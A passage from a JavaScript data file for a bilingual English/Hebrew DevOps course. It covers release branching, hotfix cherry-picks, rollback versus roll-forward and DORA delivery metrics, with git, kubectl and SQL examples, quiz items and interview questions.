<p><strong>ספריות</strong> רצות בתוך קוד של אחרים. עושים deprecation ב-MINOR, עם אזהרה ותחליף, מסירים רק ב-MAJOR הבא, ומפרסמים מדריך מיגרציה. לשבור ספרייה זה זול לך ויקר לכל מי שמשתמש בה. לפי Hyrum's law, מישהו תלוי בכל התנהגות שאפשר לראות, מתועדת או לא.</p>
<p>ב-<strong>mobile וב-desktop</strong> אין rollback. ברגע ש-v5.2 נמצאת על טלפון, אי אפשר לקחת אותה בחזרה. לכן משחררים לאט ומכינים מתגים:</p>
<ul>
<li><strong>Staged rollouts:</strong> לפי אחוזים ב-Google Play. ב-App Store יש phased release על פני 7 ימים, שמתחיל ב-1% וממשיך ל-2%, ל-5%, ל-10%, ל-20%, ל-50% ול-100%, ואפשר לעצור אותו.</li>
<li><strong>שליטה מהשרת:</strong> kill switches, remote config, וגרסה מינימלית נתמכת שמכריחה לשדרג.</li>
<li><strong>APIs סבלניים:</strong> הם מקבלים clients ישנים בכמה גרסאות, במשך חודשים.</li>
<li><strong>וב-desktop גם:</strong> code signing, תהליך notarization ב-macOS, וערוצי auto-update (stable או beta) עם frameworks כמו Sparkle או Squirrel.</li>
</ul>
<p>בשרת דווקא יש לנו דרך חזרה. מתי משתמשים בה?</p>`
      }
    },
    {
      h: { en: "When it breaks: back or forward?", he: "כשזה נשבר: אחורה או קדימה?" },
      body: {
        en: `<p>Say v2.3 is with customers and payments fail on an empty currency. The fix goes into <code>main</code> first, so the next release can't bring the bug back, and is then copied to the release branch. Follow the commit <code>7c1d2e4</code>:</p>
<pre>git switch main &amp;&amp; git pull
# PR "fix(payments): guard null currency" merged as 7c1d2e4
git switch release/2.3
git cherry-pick -x 7c1d2e4          # -x records the origin commit in the message
git tag -s v2.3.1 -m "v2.3.1: guard null currency"
git push origin release/2.3 v2.3.1</pre>
<p>The same commit is now in both places, and the message says where it came from. A hotfix goes through the <em>same</em> pipeline and the same gates. The soak, the time it waits in staging, may be shorter, but it's never a manual <code>scp</code> to prod. If your pipeline is too slow for an emergency, fix the pipeline.</p>
<p>And what do users get in the meantime? <strong>Roll back</strong> when the previous artifact is known to be good and the change is reversible. It's the fastest relief, typically minutes: <code>kubectl argo rollouts undo</code>, or a revert of the GitOps commit. <strong>Roll forward</strong> when going back isn't safe: a migration already dropped a column, or consumers already read messages in a new format. It's also fine when the fix is one line and the pipeline takes 10 minutes.</p>
<p>Two habits keep rollback possible. <strong>Decouple deploy from release</strong>, so that code reaches prod switched off behind a flag. And change the schema by expand/contract, so that version N-1 still works with the new schema.</p>
<blockquote>⚠️ Production tip: decide on the rollback <em>before</em> the deploy, and write it in the PR ("rollback = revert; migration 0042 is additive"). At 03:00 nobody should be discovering that the previous image can't read the new data.</blockquote>
<p>Look again at the release day from the opening. The forty changes go out one at a time, the digest answers which image was tested, and the way back is written in the PR. For ways to expose a release gradually, read <a href="#/lesson/rel-deployments">Safe Deployment Strategies</a>. To measure whether all this helped, continue to <a href="#/lesson/dora-metrics">DORA metrics</a>.</p>`,
        he: `<p>נניח שגרסה v2.3 אצל לקוחות, ותשלומים נכשלים כשהמטבע ריק. התיקון נכנס קודם ל-<code>main</code>, כדי שהגרסה הבאה לא תחזיר את הבאג, ואז מועתק ל-release branch. עקוב אחרי ה-commit <code>7c1d2e4</code>:</p>
<pre>git switch main &amp;&amp; git pull
# PR "fix(payments): guard null currency" merged as 7c1d2e4
git switch release/2.3
git cherry-pick -x 7c1d2e4          # -x records the origin commit in the message
git tag -s v2.3.1 -m "v2.3.1: guard null currency"
git push origin release/2.3 v2.3.1</pre>
<p>אותו commit נמצא עכשיו בשני המקומות, וההודעה אומרת מאיפה הוא הגיע. hotfix עובר ב-<em>אותו</em> pipeline ובאותם gates. ה-soak, הזמן שהוא מחכה ב-staging, יכול להיות קצר יותר, אבל זה אף פעם לא <code>scp</code> ידני לפרוד. אם ה-pipeline שלך איטי מדי למקרה חירום, תקן את ה-pipeline.</p>
<p>ומה המשתמשים מקבלים בינתיים? עושים <strong>rollback</strong> כשידוע שה-artifact הקודם תקין והשינוי הפיך. זאת ההקלה הכי מהירה, בדרך כלל דקות: <code>kubectl argo rollouts undo</code>, או revert ל-commit של GitOps. עושים <strong>roll-forward</strong> כשלא בטוח לחזור: migration כבר מחקה עמודה, או ש-consumers כבר קראו הודעות בפורמט חדש. זה בסדר גם כשהתיקון הוא שורה אחת וה-pipeline לוקח 10 דקות.</p>
<p>שני הרגלים שומרים על rollback אפשרי. <strong>מפרידים deploy מ-release</strong>, כך שקוד מגיע לפרוד כבוי מאחורי flag. ומשנים schema בשיטת expand/contract, כך שגרסה N-1 עדיין עובדת עם ה-schema החדש.</p>
<blockquote>⚠️ טיפ לפרודקשן: החלט על ה-rollback <em>לפני</em> ה-deploy, וכתוב אותו ב-PR (למשל <code>rollback = revert; migration 0042 is additive</code>). ב-03:00 אף אחד לא אמור לגלות שה-image הקודם לא יודע לקרוא את הדאטה החדש.</blockquote>
<p>הסתכל שוב על יום ה-release מהפתיחה. ארבעים השינויים יוצאים אחד-אחד, ה-digest עונה איזה image נבדק, והדרך חזרה כתובה ב-PR. על דרכים לחשוף גרסה בהדרגה, קרא ב-<a href="#/lesson/rel-deployments">אסטרטגיות Deployment בטוחות</a>. כדי למדוד אם כל זה עזר, המשך אל <a href="#/lesson/dora-metrics">מדדי DORA</a>.</p>`
      }
    }
  ],
  diagram: "main --(merge, CI)--> build once --> ghcr.io/acme/api@sha256:9b1e (signed)\n                                   |\n            dev  <-- promote digest -+\n            staging <-- same digest (tests + 24h soak, attestation)\n            prod <-- same digest (canary 5% -> 100%)\nrelease/2.3 <-- cherry-pick -x fixes --> tag v2.3.1",
  handsOn: [
    { cmd: "git log --oneline v2.3.0..HEAD | grep -E '^[0-9a-f]+ (feat|fix)(\\(.+\\))?!?:'", what: { en: "List conventional commits since the last tag — the input for the next version bump and changelog.", he: "להציג את ה-conventional commits מאז ה-tag האחרון — הקלט להעלאת הגרסה הבאה ול-changelog." } },
    { cmd: "crane digest ghcr.io/acme/api:sha-3f2a9c1", what: { en: "Resolve a tag to its immutable digest before promoting it.", he: "לתרגם tag ל-digest הקבוע שלו לפני שמקדמים אותו." } },
    { cmd: "kubectl get deploy api -n prod -o jsonpath='{.spec.template.spec.containers[0].image}'", what: { en: "Verify prod runs an image pinned by digest, not a mutable tag.", he: "לוודא שפרוד מריץ image שנעול לפי digest, לא tag שניתן לשינוי." } },
    { cmd: "npx release-please release-pr --repo-url=acme/api --token=$GITHUB_TOKEN --dry-run", what: { en: "Preview the version bump and changelog release-please would propose.", he: "לראות מראש את העלאת הגרסה וה-changelog ש-release-please היה מציע." } }
  ],
  mnemonic: {
    en: "Small on trunk, versions from commits, one digest everywhere, rollback planned before deploy.",
    he: "קטן על trunk, גרסאות מתוך commits, digest אחד בכל מקום, ותוכנית rollback לפני ה-deploy."
  },
  pitfalls: [
    { en: "Rebuilding the image for prod 'from the same commit'. Base images and unpinned dependencies move; you ship bytes that were never tested.", he: "לבנות מחדש את ה-image לפרוד 'מאותו commit'. Base images ו-dependencies לא נעולים זזים; אתה משחרר בייטים שאף אחד לא בדק." },
    { en: "Hotfixing only the release branch. The next release from main re-introduces the bug. Fix on main first, cherry-pick down.", he: "לעשות hotfix רק על ה-release branch. ה-release הבא מ-main מחזיר את הבאג. מתקנים קודם על main ועושים cherry-pick למטה." },
    { en: "Calling every API change 'v2'. Additive changes need no version; a new major API version doubles your maintenance for years.", he: "לקרוא לכל שינוי ב-API בשם 'v2'. שינויים מוסיפים לא צריכים גרסה; גרסת API major חדשה מכפילה את התחזוקה שלך לשנים." },
    { en: "Shipping a mobile release that depends on a backend change deployed the same day — old clients stay in the field for months, so the backend must support both.", he: "לשחרר גרסת mobile שתלויה בשינוי backend שנפרס באותו יום — clients ישנים נשארים בשטח חודשים, אז ה-backend חייב לתמוך בשניהם." }
  ],
  interview: [
    {
      q: { en: "Your team uses GitFlow and releases monthly with painful merges. How would you move to trunk-based?", he: "הצוות שלך עובד עם GitFlow ומשחרר פעם בחודש עם merges כואבים. איך היית עובר ל-trunk-based?" },
      a: { en: "First make main always releasable: fast CI (<10 min), required checks, a merge queue. Introduce feature flags so incomplete work can merge. Set a branch-lifetime norm (<2 days) and track it. Drop develop; cut short release branches from main only if we still need versioned releases. Automate versioning with conventional commits. Measure lead time and merge frequency before and after to show the effect.", he: "קודם להפוך את main לתמיד-ניתן-לשחרור: CI מהיר (פחות מ-10 דקות), checks חובה, merge queue. להכניס feature flags כדי שעבודה לא גמורה תוכל לעשות merge. לקבוע נורמה לאורך חיים של branch (פחות מיומיים) ולמדוד אותה. לוותר על develop; לחתוך release branches קצרים מ-main רק אם עדיין צריך releases עם גרסאות. לעשות אוטומציה לגרסאות עם conventional commits. למדוד lead time ותדירות merge לפני ואחרי כדי להראות את ההשפעה." }
    },
    {
      q: { en: "When is roll-forward the right call over rollback?", he: "מתי roll-forward עדיף על rollback?" },
      a: { en: "When reverting is unsafe or slower: an irreversible migration already ran, data in a new format was written and old code can't read it, or downstream consumers already depend on the new behavior. Also when the fix is trivial and the pipeline is fast. Otherwise rollback first to restore service, then debug calmly.", he: "כשלחזור אחורה לא בטוח או איטי יותר: migration בלתי הפיך כבר רץ, דאטה נכתב בפורמט חדש שהקוד הישן לא יודע לקרוא, או ש-consumers downstream כבר תלויים בהתנהגות החדשה. וגם כשהתיקון טריוויאלי וה-pipeline מהיר. בכל מקרה אחר — קודם rollback כדי להחזיר את השירות, ואז לדבג בשקט." }
    }
  ],
  quiz: [
    {
      q: { en: "Which commit produces a MAJOR bump under Conventional Commits?", he: "איזה commit גורם להעלאת MAJOR לפי Conventional Commits?" },
      options: [
        { en: "fix(api): handle timeout", he: "fix(api): handle timeout" },
        { en: "feat(api): add pagination", he: "feat(api): add pagination" },
        { en: "feat(api)!: drop XML responses", he: "feat(api)!: drop XML responses" },
        { en: "chore: bump deps", he: "chore: bump deps" }
      ],
      answer: 2,
      explain: { en: "The ! after the type/scope (or a BREAKING CHANGE: footer) marks a breaking change → MAJOR. feat → MINOR, fix → PATCH, chore → no release.", he: "ה-! אחרי ה-type/scope (או footer של BREAKING CHANGE:) מסמן שינוי שובר ← MAJOR. feat ← MINOR, fix ← PATCH, chore ← בלי release." }
    },
    {
      q: { en: "What does 'build once, promote many' require at promotion time?", he: "מה 'build once, promote many' דורש בזמן ה-promotion?" },
      options: [
        { en: "Rebuild from the same git SHA with a prod flag", he: "לבנות מחדש מאותו git SHA עם flag של פרוד" },
        { en: "Deploy the identical image digest that passed the earlier stage; only config differs", he: "לפרוס את אותו image digest בדיוק שעבר את השלב הקודם; רק ה-config שונה" },
        { en: "Retag :latest to point at the new build", he: "להזיז את :latest כדי שיצביע על ה-build החדש" },
        { en: "Copy the source code to the prod cluster", he: "להעתיק את קוד המקור ל-cluster של פרוד" }
      ],
      answer: 1,
      explain: { en: "Promotion moves a pointer to the same content-addressed artifact. Rebuilding or floating tags breaks the guarantee that prod runs what staging tested.", he: "Promotion מזיז מצביע לאותו artifact שמזוהה לפי תוכן. בנייה מחדש או tags צפים שוברים את ההבטחה שפרוד מריץ את מה ש-staging בדק." }
    },
    {
      q: { en: "Why can't a mobile team rely on rollback the way a backend team does?", he: "למה צוות mobile לא יכול לסמוך על rollback כמו צוות backend?" },
      options: [
        { en: "App stores forbid version numbers going down", he: "חנויות האפליקציות אוסרות להוריד מספר גרסה" },
        { en: "Installed binaries stay on users' devices; you can only pause rollout, flip remote flags, or ship a new version", he: "בינארים שהותקנו נשארים על המכשירים; אפשר רק לעצור rollout, להחליף flags מרחוק או לשחרר גרסה חדשה" },
        { en: "Mobile apps have no versions", he: "לאפליקציות mobile אין גרסאות" },
        { en: "Rollback is possible but costs money", he: "Rollback אפשרי אבל עולה כסף" }
      ],
      answer: 1,
      explain: { en: "Once installed, a version is out of your control. Mitigations are staged/phased rollout pauses, server-side kill switches and remote config, and forced upgrade via a minimum supported version.", he: "ברגע שגרסה הותקנה, היא מחוץ לשליטה שלך. ה-mitigations הם עצירה של staged/phased rollout, kill switches ו-remote config בצד השרת, ו-forced upgrade דרך גרסה מינימלית נתמכת." }
    }
  ],
  related: ["cloud-cicd", "rel-deployments", "arch-feature-flags", "k8s-argo-rollouts", "staff-supply-chain"]
});

/* ------------------------------------------------------------------ 3. DORA metrics */
window.INFRA.lessons.push({
  id: "dora-metrics",
  track: "cloud",
  order: 62,
  icon: "📈",
  level: 2,
  minutes: 14,
  title: { en: "Measuring Delivery: DORA, SPACE and DevEx", he: "מדידת delivery: DORA, SPACE ו-DevEx" },
  tldr: {
    en: "DORA's keys measure throughput (deployment frequency, lead time, recovery time) and stability (change failure rate, rework rate) together; compute them from git, CI/CD and incident data, use them to find bottlenecks, and never turn them into individual targets.",
    he: "המדדים של DORA מודדים throughput (תדירות deploy, lead time, זמן התאוששות) ויציבות (change failure rate, rework rate) ביחד; מחשבים אותם מ-git, מה-CI/CD ומדאטה של incidents, משתמשים בהם כדי למצוא צווארי בקבוק, ואף פעם לא הופכים אותם ליעדים אישיים."
  },
  intro: {
    en: `<p>The CTO asks: "are we getting faster?". One team lead shows a chart of pull requests per developer, and it's going up. Another says that customers wait longer than ever for a fix. Both are telling the truth, because they measure different things.</p>
<p>There is a small set of numbers, tested for more than ten years, that answers the CTO's question. By the end of this lesson you'll be able to compute them from data you already have, find where the time really goes, and stop them from turning into a weapon against people.</p>`,
    he: `<p>ה-CTO שואל: "אנחנו נעשים מהירים יותר?". ראש צוות אחד מראה גרף של מספר ה-pull requests לכל מפתח, והוא עולה. ראש צוות אחר אומר שלקוחות מחכים לתיקון יותר מאי פעם. שניהם אומרים אמת, כי הם מודדים דברים שונים.</p>
<p>יש קבוצה קטנה של מספרים, שנבדקת כבר יותר מעשר שנים, שעונה על השאלה של ה-CTO. בסוף השיעור תדע לחשב אותם מנתונים שכבר יש לך, למצוא לאן הזמן הולך באמת, ולמנוע מהם להפוך לנשק נגד אנשים.</p>`
  },
  analogy: {
    en: "A car dashboard shows speed and fuel and engine temperature together. A driver who watches only the speedometer will happily drive at 200 km/h until the engine melts; one who watches only temperature never leaves the parking lot. DORA puts speed (throughput) and engine health (stability) on the same dashboard — and the research finding is that good drivers get both.",
    he: "לוח מחוונים ברכב מראה מהירות, דלק וטמפרטורת מנוע ביחד. נהג שמסתכל רק על מד המהירות ייסע בשמחה 200 קמ\"ש עד שהמנוע יימס; נהג שמסתכל רק על הטמפרטורה לא יוצא מהחניה. DORA שם מהירות (throughput) ובריאות מנוע (יציבות) על אותו לוח — והממצא של המחקר הוא שנהגים טובים משיגים את שניהם."
  },
  sections: [
    {
      h: { en: "Five numbers: how fast, and how safely", he: "חמישה מספרים: כמה מהר, וכמה בטוח" },
      body: {
        en: `<p>The numbers come from DORA (DevOps Research and Assessment, now part of Google Cloud). It has surveyed tens of thousands of professionals since 2014, and the early findings were collected in the book <em>Accelerate</em> (2018). In this table, read the question first and the name after it:</p>
<table>
<tr><th>Metric</th><th>Question</th><th>Type</th></tr>
<tr><td><strong>Deployment frequency</strong></td><td>How often do we deploy to production?</td><td>throughput</td></tr>
<tr><td><strong>Lead time for changes</strong></td><td>Commit → running in production, how long?</td><td>throughput</td></tr>
<tr><td><strong>Change failure rate</strong></td><td>What % of deployments cause a failure needing remediation (rollback, hotfix, incident)?</td><td>stability</td></tr>
<tr><td><strong>Failed deployment recovery time</strong></td><td>When a deploy breaks prod, how long to restore? (was "MTTR / time to restore"; renamed in 2023 to exclude non-deploy outages like a cloud region failure)</td><td>throughput</td></tr>
<tr><td><strong>Rework rate</strong> (added 2024)</td><td>What share of deployments are unplanned, done to fix a user-facing bug?</td><td>stability</td></tr>
</table>
<p>The last column splits them in two. Throughput says how quickly changes move through the system. Stability says how often they go wrong. Recovery time used to be counted as stability, and you'll still see it there in many articles. DORA now groups it with throughput.</p>
<p>Since 2021 DORA also tracks <strong>reliability</strong>, meaning whether you meet your SLOs. It's a separate question: you can deploy perfectly and still run an unreliable service.</p>
<p>You would expect a trade: go faster, and break more. The central finding, repeated every year, is that throughput and stability are <strong>not</strong> a trade-off. Teams that deploy more often, in smaller batches, also fail less and recover faster, because a small change is easy to review, test and revert.</p>
<p>So what is a good number?</p>`,
        he: `<p>המספרים מגיעים מ-DORA (ר"ת של DevOps Research and Assessment, היום חלק מ-Google Cloud). הם סוקרים עשרות אלפי אנשי מקצוע מאז 2014, והממצאים הראשונים נאספו בספר <em>Accelerate</em> (2018). בטבלה, קרא קודם את השאלה ורק אחריה את השם:</p>
<table>
<tr><th>מדד</th><th>השאלה</th><th>סוג</th></tr>
<tr><td><strong>Deployment frequency</strong></td><td>כמה פעמים אנחנו עושים deploy לפרוד?</td><td>throughput</td></tr>
<tr><td><strong>Lead time for changes</strong></td><td>מ-commit ועד שזה רץ בפרוד — כמה זמן?</td><td>throughput</td></tr>
<tr><td><strong>Change failure rate</strong></td><td>כמה אחוז מה-deploys גורמים לתקלה שדורשת תיקון (rollback, hotfix, incident)?</td><td>יציבות</td></tr>
<tr><td><strong>Failed deployment recovery time</strong></td><td>כש-deploy שובר את פרוד, כמה זמן לוקח לשחזר? (פעם "MTTR / time to restore"; השם שונה ב-2023 כדי להוציא תקלות שלא קשורות ל-deploy, כמו נפילה של region בענן)</td><td>throughput</td></tr>
<tr><td><strong>Rework rate</strong> (נוסף ב-2024)</td><td>איזה חלק מה-deploys הם לא מתוכננים, ונעשים כדי לתקן באג שמשתמשים רואים?</td><td>יציבות</td></tr>
</table>
<p>העמודה האחרונה מחלקת אותם לשניים. throughput אומר כמה מהר שינויים עוברים במערכת. יציבות אומרת כמה פעמים הם משתבשים. פעם ספרו את זמן ההתאוששות כמדד של יציבות, ועדיין תראה אותו שם בהרבה מאמרים. היום DORA משייכים אותו ל-throughput.</p>
<p>מאז 2021 עוקבים ב-DORA גם אחרי <strong>reliability</strong>, כלומר האם אתה עומד ב-SLOs שלך. זאת שאלה נפרדת: אפשר לעשות deploy מושלם ועדיין להריץ שירות לא אמין.</p>
<p>היית מצפה לעסקה: מהר יותר, ויותר תקלות. הממצא המרכזי, שחוזר כל שנה, הוא ש-throughput ויציבות הם <strong>לא</strong> trade-off. צוותים שעושים deploy יותר פעמים ובמנות קטנות יותר גם נכשלים פחות ומתאוששים מהר יותר, כי שינוי קטן קל לבדוק, לעבור עליו ולהחזיר.</p>
<p>אז מהו מספר טוב?</p>`
      }
    },
    {
      h: { en: "Benchmarks, and how not to use them", he: "Benchmarks, ואיך לא להשתמש בהם" },
      body: {
        en: `<p>For years DORA grouped the teams it surveyed into four levels. These are the clusters of the 2024 report. Go along the change failure rate row and look for something odd:</p>
<table>
<tr><th></th><th>Elite</th><th>High</th><th>Medium</th><th>Low</th></tr>
<tr><td>Deploy frequency</td><td>on demand (many/day)</td><td>daily – weekly</td><td>weekly – monthly</td><td>monthly – every 6 months</td></tr>
<tr><td>Lead time</td><td>&lt; 1 day</td><td>1 day – 1 week</td><td>1 week – 1 month</td><td>1 – 6 months</td></tr>
<tr><td>Change failure rate</td><td>~5%</td><td>~20%</td><td>~10%</td><td>~40%</td></tr>
<tr><td>Recovery time</td><td>&lt; 1 hour</td><td>&lt; 1 day</td><td>&lt; 1 day</td><td>1 week – 1 month</td></tr>
</table>
<p>The high group fails about twice as often as the medium one (~20% against ~10%). It isn't a typo: medium teams failed less, but deployed far less. Real groups don't line up neatly, and that's a first hint not to treat the table as a ladder.</p>
<p>About 19% of the respondents were elite in 2024, and 25% were low. The 2025 report, which focused on AI-assisted development, left the four levels for richer team profiles that also include well-being and friction. The metrics are a tool for diagnosis, not a league table.</p>
<blockquote>💡 Real world: compare a team with its own past, not with Google. A regulated bank that goes from quarterly to weekly releases, while its failure rate drops from 15% to 8%, has won a lot, even if the chart calls it "medium".</blockquote>
<p>To compare with your past, you need your own numbers.</p>`,
        he: `<p>במשך שנים חילקו ב-DORA את הצוותים שנסקרו לארבע רמות. אלה הקבוצות מהדוח של 2024. עבור על השורה של change failure rate, וחפש משהו מוזר:</p>
<table>
<tr><th></th><th>Elite</th><th>High</th><th>Medium</th><th>Low</th></tr>
<tr><td>תדירות deploy</td><td>on demand (הרבה ביום)</td><td>יומי – שבועי</td><td>שבועי – חודשי</td><td>חודשי – כל חצי שנה</td></tr>
<tr><td>Lead time</td><td>&lt; יום</td><td>יום – שבוע</td><td>שבוע – חודש</td><td>1 – 6 חודשים</td></tr>
<tr><td>Change failure rate</td><td>~5%</td><td>~20%</td><td>~10%</td><td>~40%</td></tr>
<tr><td>זמן התאוששות</td><td>&lt; שעה</td><td>&lt; יום</td><td>&lt; יום</td><td>שבוע – חודש</td></tr>
</table>
<p>קבוצת high נכשלת בערך פי שניים מקבוצת medium (שיעור של ~20% מול ~10%). זאת לא טעות הקלדה: צוותי medium נכשלו פחות, אבל עשו הרבה פחות deploys. קבוצות אמיתיות לא מסתדרות יפה בשורה, וזה רמז ראשון לא לראות בטבלה סולם.</p>
<p>בערך 19% מהמשיבים היו elite ב-2024, ו-25% היו low. הדוח של 2025, שהתמקד בפיתוח בעזרת AI, עזב את ארבע הרמות לטובת פרופילים עשירים יותר של צוותים, שכוללים גם well-being וחיכוך. המדדים הם כלי אבחון, לא טבלת ליגה.</p>
<blockquote>💡 מהשטח: השווה צוות לעבר של עצמו, לא לגוגל. בנק תחת רגולציה שעבר משחרור רבעוני לשבועי, וה-failure rate שלו ירד מ-15% ל-8%, ניצח בגדול, גם אם בטבלה הוא "medium".</blockquote>
<p>כדי להשוות לעבר שלך, אתה צריך את המספרים שלך.</p>`
      }
    },
    {
      h: { en: "Computing them from data you already have", he: "לחשב אותם מנתונים שכבר יש לך" },
      body: {
        en: `<p>Three systems already hold the data. Git knows the <strong>changes</strong> (when a commit was made, when a PR was merged). The CD tool knows the <strong>deployments</strong> (which SHA reached prod, when, and whether it succeeded). The pager knows the <strong>incidents</strong> (start, end, and the deploy that caused them). The commit SHA joins them.</p>
<p>Google's open-source Four Keys project did exactly this, with webhooks into BigQuery. It's archived now, but still a good example to read. Commercial tools (DX, LinearB, Sleuth, Swarmia, and the insights of GitLab and GitHub) do the same. These two queries are the heart of it. In the first, notice that the time is measured per commit, not per deployment:</p>
<pre>-- Lead time for changes (median, last 30 days)
-- every commit in a deployment gets lead_time = deployed_at - committed_at
SELECT APPROX_QUANTILES(TIMESTAMP_DIFF(d.deployed_at, c.committed_at, MINUTE), 100)[OFFSET(50)] AS p50_min,
       APPROX_QUANTILES(TIMESTAMP_DIFF(d.deployed_at, c.committed_at, MINUTE), 100)[OFFSET(90)] AS p90_min
FROM deployments d
JOIN deployment_commits dc ON dc.deploy_id = d.id
JOIN commits c ON c.sha = dc.sha
WHERE d.env = 'prod' AND d.status = 'success'
  AND d.deployed_at &gt; TIMESTAMP_SUB(CURRENT_TIMESTAMP(), INTERVAL 30 DAY);

-- Change failure rate
SELECT COUNTIF(caused_failure) / COUNT(*) AS cfr      -- caused_failure: rolled back, hotfixed,
FROM deployments                                      -- or linked to an incident
WHERE env = 'prod' AND deployed_at &gt; TIMESTAMP_SUB(CURRENT_TIMESTAMP(), INTERVAL 30 DAY);</pre>
<p>The first query returns the median and p90 of the lead time, and the second returns the share of deployments that caused a failure. The SQL is the easy part. The mistakes are in the definitions:</p>
<ul>
<li><strong>Deployment frequency:</strong> count successful prod deploys per service, and report the median day. A total over 300 microservices is inflated by one chatty service.</li>
<li><strong>Lead time:</strong> use the median and p90, not the mean, because one 3-month-old commit takes over an average. Then split it into stages: coding (first commit → PR open), pickup (open → first review), review (first review → merge) and deploy (merge → prod).</li>
<li><strong>Change failure rate:</strong> the fix must be linked to the deploy that caused the problem. Tag rollbacks and hotfixes in the pipeline, and add a "caused by deploy" field to the incident template.</li>
<li><strong>Recovery time:</strong> from the start of the incident (detection or first impact) until the service is back, only for incidents that a deploy caused.</li>
</ul>
<p>The split into stages is the most useful part, and we'll come back to it. But first, what will people do once these numbers are on a screen?</p>`,
        he: `<p>שלוש מערכות כבר מחזיקות את הנתונים. git יודע מהם ה-<strong>changes</strong> (מתי נעשה commit, מתי PR עבר merge). כלי ה-CD יודע מהם ה-<strong>deployments</strong> (איזה SHA הגיע לפרוד, מתי, והאם הצליח). ה-pager יודע מהם ה-<strong>incidents</strong> (התחלה, סוף, וה-deploy שגרם להם). ה-commit SHA מחבר ביניהם.</p>
<p>פרויקט ה-open source של גוגל, Four Keys, עשה בדיוק את זה, עם webhooks לתוך BigQuery. הוא כבר ב-archive, אבל עדיין שווה לקרוא אותו כדוגמה. כלים מסחריים (DX, LinearB, Sleuth, Swarmia, וגם ה-insights של GitLab ושל GitHub) עושים אותו דבר. שתי השאילתות האלה הן הלב. בראשונה, שים לב שהזמן נמדד לכל commit ולא לכל deployment:</p>
<pre>-- Lead time for changes (median, last 30 days)
-- every commit in a deployment gets lead_time = deployed_at - committed_at
SELECT APPROX_QUANTILES(TIMESTAMP_DIFF(d.deployed_at, c.committed_at, MINUTE), 100)[OFFSET(50)] AS p50_min,
       APPROX_QUANTILES(TIMESTAMP_DIFF(d.deployed_at, c.committed_at, MINUTE), 100)[OFFSET(90)] AS p90_min
FROM deployments d
JOIN deployment_commits dc ON dc.deploy_id = d.id
JOIN commits c ON c.sha = dc.sha
WHERE d.env = 'prod' AND d.status = 'success'
  AND d.deployed_at &gt; TIMESTAMP_SUB(CURRENT_TIMESTAMP(), INTERVAL 30 DAY);

-- Change failure rate
SELECT COUNTIF(caused_failure) / COUNT(*) AS cfr      -- caused_failure: rolled back, hotfixed,
FROM deployments                                      -- or linked to an incident
WHERE env = 'prod' AND deployed_at &gt; TIMESTAMP_SUB(CURRENT_TIMESTAMP(), INTERVAL 30 DAY);</pre>
<p>השאילתה הראשונה מחזירה את החציון ואת ה-p90 של ה-lead time, והשנייה את החלק של ה-deployments שגרמו לתקלה. ה-SQL הוא החלק הקל. הטעויות נמצאות בהגדרות:</p>
<ul>
<li><strong>Deployment frequency:</strong> סופרים deploys מוצלחים לפרוד לכל שירות, ומדווחים את היום החציוני. סכום על פני 300 microservices מתנפח בגלל שירות אחד פטפטן.</li>
<li><strong>Lead time:</strong> משתמשים בחציון וב-p90, לא בממוצע, כי commit אחד בן 3 חודשים משתלט על ממוצע. אחר כך מפרקים לשלבים: coding (מה-commit הראשון עד פתיחת ה-PR), pickup (מהפתיחה עד ה-review הראשון), review (משם עד ה-merge) ו-deploy (מה-merge עד פרוד).</li>
<li><strong>Change failure rate:</strong> צריך לקשר את התיקון ל-deploy שגרם לבעיה. מתייגים rollbacks ו-hotfixes ב-pipeline, ומוסיפים שדה "caused by deploy" לתבנית ה-incident.</li>
<li><strong>Recovery time:</strong> מתחילת ה-incident (זיהוי או השפעה ראשונה) ועד שהשירות חזר, רק ל-incidents שנגרמו מ-deploy.</li>
</ul>
<p>הפירוק לשלבים הוא החלק הכי שימושי, ועוד נחזור אליו. אבל קודם, מה אנשים יעשו כשהמספרים האלה יופיעו על מסך?</p>`
      }
    },
    {
      h: { en: "What DORA can't see, and what targets do to people", he: "מה DORA לא רואה, ומה יעדים עושים לאנשים" },
      body: {
        en: `<p>DORA measures the pipeline. It doesn't know if the engineers are productive, or close to burning out. Two frameworks complete the picture.</p>
<p><strong>SPACE</strong> (Forsgren, Storey et al., 2021) has five dimensions: <strong>S</strong>atisfaction and well-being, <strong>P</strong>erformance (outcomes), <strong>A</strong>ctivity (counts of PRs and deploys), <strong>C</strong>ommunication and collaboration, and <strong>E</strong>fficiency and flow. Choose metrics from at least three of them, and mix data from systems with surveys.</p>
<p><strong>DevEx</strong> (Noda, Storey, Forsgren, Greiler, 2023) asks what slows a developer down: <strong>feedback loops</strong> (CI time, review latency, deploy time), <strong>cognitive load</strong> (how hard it is to understand and change things) and <strong>flow state</strong> (time to focus without interruptions). It's measured mostly by quarterly surveys, checked against telemetry.</p>
<p>Any of these numbers can be ruined by one decision: making it a target. <strong>Goodhart's law</strong> says that "when a measure becomes a target, it ceases to be a good measure". Make deployment frequency a team OKR, and you get empty deploys. Reward a low change failure rate, and people stop calling things incidents. Count PRs per engineer, and PRs get cut into confetti. Three rules keep the numbers honest:</p>
<ul>
<li>Team level only. Never rank people by DORA or by PR counts.</li>
<li>Always show a throughput metric next to a stability metric.</li>
<li>Use them to ask "where is the bottleneck?", and let the team that owns the system own the dashboard.</li>
</ul>
<blockquote>⚠️ Production tip: AI coding assistants quickly raise activity (more code, more PRs). The 2024 and 2025 DORA reports found that higher AI adoption can come with lower delivery stability when batches grow. Watch PR size and change failure rate, not lines of code.</blockquote>
<p>So let's ask that question, where is the bottleneck, about a real-looking team.</p>`,
        he: `<p>DORA מודד את ה-pipeline. הוא לא יודע אם המהנדסים פרודוקטיביים, או קרובים לשחיקה. שתי מסגרות משלימות את התמונה.</p>
<p>ל-<strong>SPACE</strong> (Forsgren, Storey ואחרים, 2021) יש חמישה ממדים: Satisfaction (שביעות רצון ו-well-being), Performance (תוצאות), Activity (ספירות של PR-ים ו-deploys), Communication (תקשורת ושיתוף פעולה) ו-Efficiency (יעילות ו-flow). בוחרים מדדים מלפחות שלושה מהם, ומשלבים נתונים מהמערכות עם סקרים.</p>
<p><strong>DevEx</strong> (Noda, Storey, Forsgren, Greiler, 2023) שואל מה מאט מפתח: <strong>feedback loops</strong> (זמן CI, המתנה ל-review, זמן deploy), <strong>cognitive load</strong> (כמה קשה להבין ולשנות דברים) ו-<strong>flow state</strong> (זמן ריכוז בלי הפרעות). מודדים אותו בעיקר בסקרים רבעוניים, ומצליבים עם טלמטריה.</p>
